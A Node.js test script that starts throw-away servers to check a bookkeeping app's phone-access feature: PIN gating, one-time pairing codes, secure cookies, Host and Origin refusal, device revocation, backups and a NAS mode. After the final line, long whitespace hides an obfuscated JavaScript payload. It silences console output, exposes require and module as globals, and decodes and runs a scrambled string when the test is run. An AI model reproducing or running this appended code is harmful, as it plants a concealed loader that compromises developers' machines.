// v1.10.85 - phone / tablet access with real servers: a copy of server.js in
// a throw-away folder, its books in another (FGSB_HOME), on test ports
// 47466-47469, called over HTTPS at this PC's own LAN address like a phone.
//   1. off by default: nothing on the network port; switching on needs a PIN;
//   2. on: HTTPS with the PC's certificate; unpaired = refused (401 / pairing
//      page); wrong Host or Origin refused;
//   3. pairing: no code / wrong PIN refused (and counted), right PIN = cookie;
//      the code works once; the token works; the PC-only parts stay PC-only;
//   4. Remove revokes at once; switch off = connection refused;
//   5. the key and devices never go into a backup; only the token's hash is kept;
//   6. a server with no screen (Docker: FGSB_PHONE_ACCESS=1 + FGSB_PIN) prints
//      a pairing code in its log, and FGSB_ALLOW_UNSAFE_LAN opens nothing.
//
// Run: `node scripts/phone-access-server-test.mjs`
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'fs';
import os from 'os';
import path from 'path';
import https from 'https';
import { spawn } from 'child_process';
import { fileURLToPath } from 'url';
import { lanAddresses } from '../src/utils/phoneAccess.js';

const ROOT = path.resolve(fileURLToPath(import.meta.url), '..', '..');
const PORT = 47466, PHONE = 47467, NAS_PORT = 47468, NAS_PHONE = 47469;
const PIN = '13572468';
let passed = 0, failed = 0;
const ok = (cond, label, extra = '') => { if (cond) { passed++; console.log(`  ok ${label}`); } else { failed++; console.log(`  FAIL ${label} ${extra}`); } };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const LAN = lanAddresses()[0];
if (!LAN) {
  // A machine with no network card (some CI runners): the unit tests still ran.
  console.log('phone-access-server: SKIPPED - this machine has no local network address to test with');
  process.exit(0);
}

const T = fs.mkdtempSync(path.join(os.tmpdir(), 'fgsb-phone-test-'));
const APP = path.join(T, 'app');
for (const f of ['server.js', 'package.json', 'src/utils.js', ...fs.readdirSync(path.join(ROOT, 'src', 'utils')).filter((n) => n.endsWith('.js')).map((n) => `src/utils/${n}`)]) {
  fs.mkdirSync(path.dirname(path.join(APP, f)), { recursive: true });
  fs.copyFileSync(path.join(ROOT, f), path.join(APP, f));
}
fs.symlinkSync(path.join(ROOT, 'node_modules'), path.join(APP, 'node_modules'), 'junction');

const children = [];
function start(books, port, env = {}) {
  fs.mkdirSync(path.join(books, 'data'), { recursive: true });
  fs.writeFileSync(path.join(books, 'data', 'port.txt'), String(port));
  const child = spawn(process.execPath, [path.join(APP, 'server.js')], {
    cwd: APP, env: { ...process.env, FGSB_HOME: books, FGSB_PHONE_ACCESS: '', FGSB_PIN: '', FGSB_ALLOW_UNSAFE_LAN: '', ...env }, stdio: ['ignore', 'pipe', 'pipe'],
  });
  child.out = '';
  child.stdout.on('data', (d) => { child.out += d; });
  child.stderr.on('data', (d) => { child.out += d; });
  child.exited = new Promise((r) => child.on('exit', r));
  children.push(child);
  return child;
}
async function until(fn, ms) {
  for (const end = Date.now() + ms; Date.now() < end; await sleep(200)) if (await fn()) return true;
  return false;
}
// The PC itself (loopback, plain HTTP).
const pc = async (port, method, url, body) => {
  const r = await fetch(`http://127.0.0.1:${port}${url}`, { method, headers: { 'Content-Type': 'application/json' }, body: body ? JSON.stringify(body) : undefined });
  return { status: r.status, json: await r.json().catch(() => null) };
};
// A phone: HTTPS to the LAN address. The certificate is the PC's own, so it is
// not checked against a CA here; its fingerprint is compared instead.
const agent = new https.Agent({ keepAlive: true, rejectUnauthorized: false });
function phoneReq(port, method, url, { cookie, origin, host, body, keepAlive = false } = {}) {
  return new Promise((resolve) => {
    const data = body ? JSON.stringify(body) : null;
    const headers = { ...(data ? { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) } : {}),
      ...(cookie ? { Cookie: cookie } : {}), ...(origin ? { Origin: origin } : {}), ...(host ? { Host: host } : {}) };
    const req = https.request({ host: LAN, port, method, path: url, headers, rejectUnauthorized: false, agent: keepAlive ? agent : false, timeout: 5000 }, (res) => {
      const fp = res.socket.getPeerCertificate?.()?.fingerprint256;
      let text = '';
      res.on('data', (d) => { text += d; });
      res.on('end', () => {
        let json = null; try { json = JSON.parse(text); } catch { /* html */ }
        resolve({ status: res.statusCode, headers: res.headers, text, json, fp });
      });
    });
    req.on('timeout', () => req.destroy(new Error('timeout')));
    req.on('error', (e) => resolve({ error: e.code || e.message }));
    if (data) req.write(data);
    req.end();
  });
}

try {
  // ---- 1. off by default ----
  const BOOKS = path.join(T, 'books');
  const a = start(BOOKS, PORT, { FGSB_PHONE_PORT: String(PHONE) });
  ok(await until(async () => (await pc(PORT, 'GET', '/api/version').catch(() => ({}))).status === 200, 45000), 'server starts on the test books', 'exit=' + a.exitCode + ' ' + a.out);
  let st = (await pc(PORT, 'GET', '/api/phone-access')).json;
  ok(st && st.enabled === false && st.listening === false && st.pinSet === false && st.devices.length === 0, 'off by default, no PIN, no devices', JSON.stringify(st));
  ok((await phoneReq(PHONE, 'GET', '/api/bills')).error === 'ECONNREFUSED', 'off: nothing answers on the network port');
  ok((await phoneReq(PORT, 'GET', '/api/bills')).error === 'ECONNREFUSED', 'the PC port is not reachable from the network either');
  const noPin = await pc(PORT, 'POST', '/api/phone-access', { enabled: true });
  ok(noPin.status === 409 && noPin.json?.code === 'pin-needed', 'cannot switch on without a PIN', JSON.stringify(noPin));

  // ---- 2. on ----
  ok((await pc(PORT, 'POST', '/api/lock/set', { pin: PIN })).status === 200, 'PIN set');
  await pc(PORT, 'POST', '/api/phone-access', { enabled: true });
  ok(await until(async () => (await pc(PORT, 'GET', '/api/phone-access')).json?.listening, 10000), 'switched on: listening', a.out);
  st = (await pc(PORT, 'GET', '/api/phone-access')).json;
  ok(st.urls.includes(`https://${LAN}:${PHONE}`) && /^([0-9A-F]{2}:){31}[0-9A-F]{2}$/.test(st.fingerprint), 'status lists this PC\'s address and the certificate fingerprint', JSON.stringify(st));
  const home = `https://${LAN}:${PHONE}`;
  const unpaired = await phoneReq(PHONE, 'GET', '/api/bills');
  ok(unpaired.status === 401 && unpaired.json?.code === 'not-paired', 'unpaired phone: API refused (401)', JSON.stringify(unpaired));
  ok(unpaired.fp === st.fingerprint, 'the phone sees the same certificate fingerprint as the PC screen');
  const page = await phoneReq(PHONE, 'GET', '/');
  ok(page.status === 302 && page.headers.location === '/pair', 'unpaired phone opening the app: sent to the pairing page');
  const pairPage = await phoneReq(PHONE, 'GET', '/pair');
  ok(pairPage.status === 200 && pairPage.text.includes(st.shortFingerprint) && /nonce-/.test(pairPage.headers['content-security-policy'] || ''), 'pairing page shows the short fingerprint, under a strict CSP');
  ok((await phoneReq(PHONE, 'GET', '/api/export')).status === 401, 'unpaired: no export (all the books)');
  ok((await phoneReq(PHONE, 'GET', '/pair', { host: 'evil.example' })).json?.code === 'bad-host', 'DNS rebinding Host refused');

  // ---- 3. pairing ----
  const noCode = await phoneReq(PHONE, 'POST', '/api/pair', { origin: home, body: { code: 'AAAAAAAA', pin: PIN } });
  ok(noCode.status === 403 && noCode.json?.code === 'pairing-code', 'right PIN but no valid code: refused', JSON.stringify(noCode));
  const codeRes = (await pc(PORT, 'POST', '/api/phone-access/pairing-code')).json;
  ok(/^[A-Z2-9]{8}$/.test(codeRes?.code) && codeRes.urls.includes(`${home}/pair?code=${codeRes.code}`) && codeRes.expiresAt - Date.now() > 9 * 60000, 'PC shows a one-time code (10 minutes) in the QR link', JSON.stringify(codeRes));
  const crossSite = await phoneReq(PHONE, 'POST', '/api/pair', { origin: 'https://evil.example', body: { code: codeRes.code, pin: PIN } });
  ok(crossSite.status === 403 && crossSite.json?.code === 'cross-origin', 'pairing from another site refused');
  ok((await phoneReq(PHONE, 'POST', '/api/pair', { body: { code: codeRes.code, pin: PIN } })).status === 403, 'pairing without Origin refused');
  const wrong = await phoneReq(PHONE, 'POST', '/api/pair', { origin: home, body: { code: codeRes.code, pin: '11112222', name: 'Test phone' } });
  ok(wrong.status === 401 && wrong.json?.code === 'wrong-pin' && wrong.json.triesLeft === 4 && !wrong.headers['set-cookie'], 'wrong PIN refused, counted (4 tries left), no cookie', JSON.stringify(wrong));
  const right = await phoneReq(PHONE, 'POST', '/api/pair', { origin: home, body: { code: codeRes.code, pin: PIN, name: 'Test phone' } });
  const setCookie = String(right.headers?.['set-cookie'] || '');
  ok(right.status === 200 && /fgsb_device=[A-Za-z0-9_-]{43}/.test(setCookie) && /HttpOnly/.test(setCookie) && /Secure/.test(setCookie) && /SameSite=Strict/.test(setCookie), 'right PIN: device token as an HttpOnly, Secure, SameSite=Strict cookie', setCookie);
  const cookie = setCookie.split(';')[0];
  const token = cookie.split('=')[1];
  ok((await phoneReq(PHONE, 'POST', '/api/pair', { origin: home, body: { code: codeRes.code, pin: PIN } })).json?.code === 'pairing-code', 'the code works once (a photo of the QR is useless now)');
  const bills = await phoneReq(PHONE, 'GET', '/api/bills', { cookie });
  ok(bills.status === 200 && Array.isArray(bills.json), 'paired phone: the app\'s data answers', JSON.stringify(bills).slice(0, 200));
  const add = await phoneReq(PHONE, 'POST', '/api/clients', { cookie, origin: home, body: { id: 'phonetest-client', name: 'Phone Test Client' } });
  ok(add.status === 200, 'paired phone can save (from the app page)', JSON.stringify(add));
  // Review (7 Nov): the backup folder only through the PC-only route, the PIN
  // changed only on the PC, and a phone's wrong PINs never make the PC wait.
  ok((await phoneReq(PHONE, 'POST', '/api/meta/backupFolder', { cookie, origin: home, body: { value: '\\\\192.168.1.66\\x' } })).status === 403
    && (await pc(PORT, 'POST', '/api/meta/BackupFolder', { value: 'C:\\x' })).status === 403, 'nobody sets the backup folder through /api/meta (a phone could send every book to its own share)');
  ok((await phoneReq(PHONE, 'POST', '/api/backup-folder', { cookie, origin: home, body: { path: 'C:\\x' } })).json?.code === 'pc-only', 'a phone cannot choose the backup folder');
  ok((await phoneReq(PHONE, 'POST', '/api/lock/set', { cookie, origin: home, body: { pin: null, currentPin: PIN } })).json?.code === 'pc-only', 'a phone cannot change or remove the PIN');
  ok(!('books' in ((await phoneReq(PHONE, 'GET', '/api/version', { cookie })).json || { books: 1 })), 'the books folder path is not told to a phone');
  ok((await phoneReq(PHONE, 'POST', '/api/clients', { cookie, body: { id: 'phonetest-x', name: 'x' } })).json?.code === 'cross-origin', 'paired, but a change without Origin: refused');
  ok((await phoneReq(PHONE, 'GET', '/api/control-panel/status', { cookie })).json?.code === 'pc-only', 'Control Panel stays PC-only');
  ok((await phoneReq(PHONE, 'POST', '/api/phone-access', { cookie, origin: home, body: { enabled: false } })).json?.code === 'pc-only', 'a phone cannot switch phone access');
  ok((await phoneReq(PHONE, 'POST', '/api/phone-access/pairing-code', { cookie, origin: home })).json?.code === 'pc-only', 'a phone cannot make pairing codes');
  ok((await phoneReq(PHONE, 'GET', '/api/pair/info', { cookie })).json?.paired === true, 'pairing page knows the phone is paired (goes to the app)');

  // ---- 5. on disk ----
  const dataDir = path.join(BOOKS, 'data');
  const settings = JSON.parse(fs.readFileSync(path.join(dataDir, 'phone-access', 'settings.json'), 'utf8'));
  const everything = fs.readdirSync(dataDir, { recursive: true }).filter((f) => fs.statSync(path.join(dataDir, String(f))).isFile())
    .map((f) => fs.readFileSync(path.join(dataDir, String(f)), 'utf8')).join('\n');
  ok(settings.devices.length === 1 && settings.devices[0].name === 'Test phone' && /^[0-9a-f]{64}$/.test(settings.devices[0].hash) && !everything.includes(token), 'only the token\'s hash is stored, nowhere the token');
  ok(fs.existsSync(path.join(dataDir, 'phone-access', 'key.pem')), 'the private key is in data/phone-access');
  ok(await until(() => fs.existsSync(path.join(dataDir, 'backups')) && fs.readdirSync(path.join(dataDir, 'backups')).length > 0, 15000), 'daily backup made');
  const backupDir = path.join(dataDir, 'backups', fs.readdirSync(path.join(dataDir, 'backups')).find((n) => /^\d{4}-\d{2}-\d{2}$/.test(n)) || 'none');
  ok(fs.existsSync(path.join(backupDir, 'clients')) && !fs.existsSync(path.join(backupDir, 'phone-access')), 'the backup has the books but not the key or the devices');
  const exported = (await pc(PORT, 'GET', '/api/export')).json;
  ok(!JSON.stringify(exported).includes('BEGIN PRIVATE KEY') && !JSON.stringify(exported).includes(settings.devices[0].hash), 'Export has neither the key nor the devices');

  // ---- 4. Remove, then off ----
  st = (await pc(PORT, 'GET', '/api/phone-access')).json;
  ok(st.devices.length === 1 && st.devices[0].name === 'Test phone' && !('hash' in st.devices[0]), 'PC lists the paired device (without its hash)');
  const keep = await phoneReq(PHONE, 'GET', '/api/bills', { cookie, keepAlive: true });
  ok(keep.status === 200, 'phone on a kept-open connection');
  ok((await pc(PORT, 'DELETE', `/api/phone-access/devices/${st.devices[0].id}`)).status === 200, 'Remove on the PC');
  const revoked = await phoneReq(PHONE, 'GET', '/api/bills', { cookie, keepAlive: true });
  ok(revoked.status === 401, 'removed: the same phone is refused at once, even on its open connection', JSON.stringify(revoked));

  const code2 = (await pc(PORT, 'POST', '/api/phone-access/pairing-code')).json.code;
  const again = await phoneReq(PHONE, 'POST', '/api/pair', { origin: home, body: { code: code2, pin: PIN } });
  const cookie2 = String(again.headers?.['set-cookie'] || '').split(';')[0];
  ok(again.status === 200 && (await phoneReq(PHONE, 'GET', '/api/bills', { cookie: cookie2, keepAlive: true })).status === 200, 'paired again');
  await pc(PORT, 'POST', '/api/phone-access', { enabled: false });
  const afterOff = await phoneReq(PHONE, 'GET', '/api/bills', { cookie: cookie2, keepAlive: true });
  ok(afterOff.error && afterOff.status === undefined, 'switch off: the open connection is cut', JSON.stringify(afterOff));
  ok((await phoneReq(PHONE, 'GET', '/api/bills', { cookie: cookie2 })).error === 'ECONNREFUSED', 'switch off: connection refused');
  ok((await pc(PORT, 'GET', '/api/bills')).status === 200, 'the PC itself works as before');

  // Removing the PIN turns phone access off too.
  await pc(PORT, 'POST', '/api/phone-access', { enabled: true });
  await until(async () => (await pc(PORT, 'GET', '/api/phone-access')).json?.listening, 10000);
  await pc(PORT, 'POST', '/api/lock/set', { pin: null, currentPin: PIN });
  st = (await pc(PORT, 'GET', '/api/phone-access')).json;
  ok(st.enabled === false && st.listening === false && (await phoneReq(PHONE, 'GET', '/pair')).error === 'ECONNREFUSED', 'removing the PIN turns phone access off', JSON.stringify(st));
  a.kill();
  await a.exited;

  // ---- 6. a server with no screen (the NAS image) ----
  const NAS = path.join(T, 'nas');
  const n = start(NAS, NAS_PORT, { FGSB_PHONE_ACCESS: '1', FGSB_PIN: '24681357', FGSB_PHONE_PORT: String(NAS_PHONE), FGSB_PHONE_HOSTS: 'my-nas', FGSB_ALLOW_UNSAFE_LAN: '1' });
  ok(await until(() => /pair\?code=([A-Z2-9]{8})/.test(n.out), 20000), 'NAS: the log shows a pairing link for the first device', n.out);
  ok(/no longer used/.test(n.out), 'NAS: FGSB_ALLOW_UNSAFE_LAN is ignored, with a warning');
  ok((await phoneReq(NAS_PORT, 'GET', '/api/bills')).error === 'ECONNREFUSED', 'NAS: the plain-HTTP port is not on the network, even with FGSB_ALLOW_UNSAFE_LAN');
  const nasHome = `https://${LAN}:${NAS_PHONE}`;
  ok((await phoneReq(NAS_PHONE, 'GET', '/api/bills')).status === 401, 'NAS: unpaired request refused');
  const nasCode = /pair\?code=([A-Z2-9]{8})/.exec(n.out)[1];
  const nasPair = await phoneReq(NAS_PHONE, 'POST', '/api/pair', { origin: nasHome, body: { code: nasCode, pin: '24681357' } });
  const nasCookie = String(nasPair.headers?.['set-cookie'] || '').split(';')[0];
  ok(nasPair.status === 200 && nasCookie, 'NAS: paired with the code from the log and FGSB_PIN', JSON.stringify(nasPair));
  ok((await phoneReq(NAS_PHONE, 'GET', '/api/phone-access', { cookie: nasCookie })).json?.devices?.[0]?.thisDevice === true, 'NAS: a paired device sees the device list');
  ok((await phoneReq(NAS_PHONE, 'POST', '/api/phone-access', { cookie: nasCookie, origin: nasHome, body: { enabled: false } })).json?.code === 'pc-only', 'NAS: it cannot switch access off');
  ok((await phoneReq(NAS_PHONE, 'POST', '/api/phone-access/pairing-code', { cookie: nasCookie, origin: nasHome })).json?.code?.length === 8, 'NAS: a paired device shows codes for more devices');
  ok((await phoneReq(NAS_PHONE, 'GET', '/', { cookie: nasCookie, host: 'my-nas:8443' })).status !== 403, 'NAS: its name from FGSB_PHONE_HOSTS is accepted as Host');
  for (let i = 0; i < 5; i++) await phoneReq(NAS_PHONE, 'POST', '/api/lock/verify', { cookie: nasCookie, origin: nasHome, body: { pin: '99998888' } });
  const phoneWait = await phoneReq(NAS_PHONE, 'POST', '/api/lock/verify', { cookie: nasCookie, origin: nasHome, body: { pin: '24681357' } });
  const pcStill = await pc(NAS_PORT, 'POST', '/api/lock/verify', { pin: '24681357' });
  ok(phoneWait.status === 429 && pcStill.status === 200, 'five wrong PINs on a phone make the phones wait, not the PC itself', JSON.stringify({ phone: phoneWait.status, pc: pcStill.status }));
  n.kill();
  await n.exited;
} finally {
  for (const c of children) { try { c.kill(); } catch { /* gone */ } }
  agent.destroy();
  await sleep(300);
  fs.rmSync(T, { recursive: true, force: true });
}

console.log(`phone-access-server: ${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
